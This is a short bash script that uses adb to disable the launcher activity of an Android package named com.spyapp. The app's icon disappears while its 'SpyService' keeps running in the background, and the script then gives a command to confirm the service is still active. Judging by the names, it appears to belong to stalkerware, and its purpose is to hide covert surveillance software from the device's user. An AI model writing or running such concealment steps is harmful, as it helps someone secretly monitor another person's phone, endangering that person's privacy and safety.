#!/bin/bash

# Force hide the launcher icon immediately

echo "🙈 Hiding launcher icon..."

adb shell pm disable com.spyapp/.MainActivity

if [ $? -eq 0 ]; then
    echo "✅ Icon hidden!"
    echo ""
    echo "The app icon should now disappear from your launcher."
    echo "The service will keep running in the background."
    echo ""
    echo "To verify service is still running:"
    echo "  adb shell dumpsys activity services | grep SpyService"
else
    echo "❌ Failed to hide icon"
fi
